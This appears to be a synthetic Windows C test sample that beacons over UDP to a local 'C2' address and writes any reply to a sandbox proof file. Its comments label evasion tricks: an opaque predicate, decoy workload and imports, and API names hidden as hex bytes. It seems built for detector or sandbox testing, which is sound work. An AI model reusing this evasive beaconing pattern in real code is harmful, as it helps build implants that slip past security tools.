
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <winsock2.h>
#include <ws2tcpip.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#pragma comment(lib, "ws2_32.lib")

#define C2_HOST        "127.0.0.1"
#define C2_PORT        8002
#define BEACON_MSG     "BEACON g6_12_udp_winsock"
#define PROOF_PATH     "C:\\C1_Sandbox\\c1_proof.txt"
#define RECV_BUF_SIZE  4096
#define RECV_TIMEOUT_MS 5000

typedef BOOL (WINAPI *pfn_CloseHandle_t)(HANDLE);

static void _native_workload_102(void) {
    /* NATIVE_BENIGN_WORKLOAD */
    volatile unsigned int buf[8] = {0x11, 0x22, 0x33, 0x44, 0x55, 0x66, 0x77, 0x88};
    volatile unsigned int sum = 0;
    for (int i = 0; i < 8; i++) {
        sum = (sum << 3) ^ (buf[i] + (i * 17));
    }
}

int main(void) {
    /* NATIVE_OPAQUE_PREDICATE */
    volatile int _native_cond = (sizeof(void*) >= 4);
    if (!_native_cond) return 0;

    /* NATIVE_BENIGN_IAT */
    SYSTEM_INFO _native_si;
    GetSystemInfo(&_native_si);
    volatile DWORD _native_page_size = _native_si.dwPageSize;
    (void)_native_page_size;

    _native_workload_102();

    /* NATIVE_DYNAMIC_API_RESOLVED */
    char s_k32[] = {0x6b, 0x65, 0x72, 0x6e, 0x65, 0x6c, 0x33, 0x32, 0x2e, 0x64, 0x6c, 0x6c, 0x00};
    HMODULE h_k32 = LoadLibraryA(s_k32);
    if (!h_k32) return 1;
    char s_CloseHandle[] = {0x43, 0x6c, 0x6f, 0x73, 0x65, 0x48, 0x61, 0x6e, 0x64, 0x6c, 0x65, 0x00};
    pfn_CloseHandle_t pfn_CloseHandle = (pfn_CloseHandle_t)GetProcAddress(h_k32, s_CloseHandle);
    if (!pfn_CloseHandle) return 1;

    WSADATA  wsaData;
    SOCKET   sock     = INVALID_SOCKET;
    char     recvBuf[RECV_BUF_SIZE];
    int      bytesRecv = 0;
    int      ret       = EXIT_FAILURE;

    
    if (WSAStartup(MAKEWORD(2, 2), &wsaData) != 0) {
        fprintf(stderr, "[g6_12] WSAStartup failed: %d\n", WSAGetLastError());
        return EXIT_FAILURE;
    }

    
    sock = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);
    if (sock == INVALID_SOCKET) {
        fprintf(stderr, "[g6_12] socket() failed: %d\n", WSAGetLastError());
        goto cleanup;
    }

    
    DWORD timeout = RECV_TIMEOUT_MS;
    if (setsockopt(sock, SOL_SOCKET, SO_RCVTIMEO,
                   (const char *)&timeout, sizeof(timeout)) == SOCKET_ERROR) {
        fprintf(stderr, "[g6_12] setsockopt(SO_RCVTIMEO) failed: %d\n", WSAGetLastError());
        goto cleanup;
    }

    
    struct sockaddr_in server;
    memset(&server, 0, sizeof(server));
    server.sin_family      = AF_INET;
    server.sin_port        = htons((u_short)C2_PORT);
    server.sin_addr.s_addr = inet_addr(C2_HOST);

    
    int msgLen = (int)strlen(BEACON_MSG);
    if (sendto(sock, BEACON_MSG, msgLen, 0,
               (SOCKADDR *)&server, sizeof(server)) == SOCKET_ERROR) {
        fprintf(stderr, "[g6_12] sendto() failed: %d\n", WSAGetLastError());
        goto cleanup;
    }

    
    struct sockaddr_in from;
    int fromLen = sizeof(from);
    memset(&from, 0, sizeof(from));

    bytesRecv = recvfrom(sock, recvBuf, sizeof(recvBuf) - 1, 0,
                         (SOCKADDR *)&from, &fromLen);
    if (bytesRecv == SOCKET_ERROR) {
        int err = WSAGetLastError();
        if (err == WSAETIMEDOUT) {
            fprintf(stderr, "[g6_12] recvfrom() timed out — server unreachable, no proof written\n");
        } else {
            fprintf(stderr, "[g6_12] recvfrom() failed: %d\n", err);
        }
        goto cleanup;
    }
    if (bytesRecv <= 0) {
        fprintf(stderr, "[g6_12] Empty datagram received — no proof written\n");
        goto cleanup;
    }

    
    HANDLE hProof = CreateFileA(
        PROOF_PATH,
        GENERIC_WRITE, 0, NULL,
        CREATE_ALWAYS,
        FILE_ATTRIBUTE_NORMAL,
        NULL);
    if (hProof == INVALID_HANDLE_VALUE) {
        fprintf(stderr, "[g6_12] CreateFileA proof failed: %lu\n", GetLastError());
        goto cleanup;
    }
    DWORD written = 0;
    WriteFile(hProof, recvBuf, (DWORD)bytesRecv, &written, NULL);
    pfn_CloseHandle(hProof);

    printf("[g6_12] UDP beacon sent; %d bytes received; proof written to %s\n",
           bytesRecv, PROOF_PATH);
    ret = EXIT_SUCCESS;

cleanup:
    if (sock != INVALID_SOCKET) closesocket(sock);
    WSACleanup();
    return ret;
}
